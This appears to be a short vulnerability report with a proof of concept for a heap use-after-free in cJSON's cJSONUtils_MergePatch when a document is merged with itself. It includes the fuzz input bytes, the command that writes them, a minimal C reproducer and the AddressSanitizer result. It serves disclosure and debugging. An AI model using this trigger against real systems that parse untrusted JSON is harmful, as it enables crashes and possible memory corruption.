# cJSON `cJSONUtils_MergePatch(doc, doc)` PoC

10-byte input used by the fuzz harness (first byte is a mode selector,
the rest is the JSON document):

```
01 7b 22 61 22 3a 22 78 22 7d
```

i.e. byte `0x01` followed by `{"a":"x"}`.

Create it with:

```sh
printf '\x01{"a":"x"}' > poc.bin     # 10 bytes
sha256sum poc.bin                    # 43b1b440ef50233082c50b2a58b9bc5795ae046f34f749c66bf2b1bc82c9043b
```

Minimal C reproducer against HEAD 6d9f244:

```c
#include "cJSON.h"
#include "cJSON_Utils.h"

int main(void)
{
    cJSON *doc = cJSON_Parse("{\"a\":\"x\"}");
    cJSON *r = cJSONUtils_MergePatch(doc, doc);  /* target == patch */
    cJSON_Delete(r);
    return 0;
}
```

Build: `clang -fsanitize=address -g -O1 -I. cJSON.c cJSON_Utils.c poc.c -lm`
Result: heap-use-after-free READ 8 at `cJSON_Utils.c:1378`.
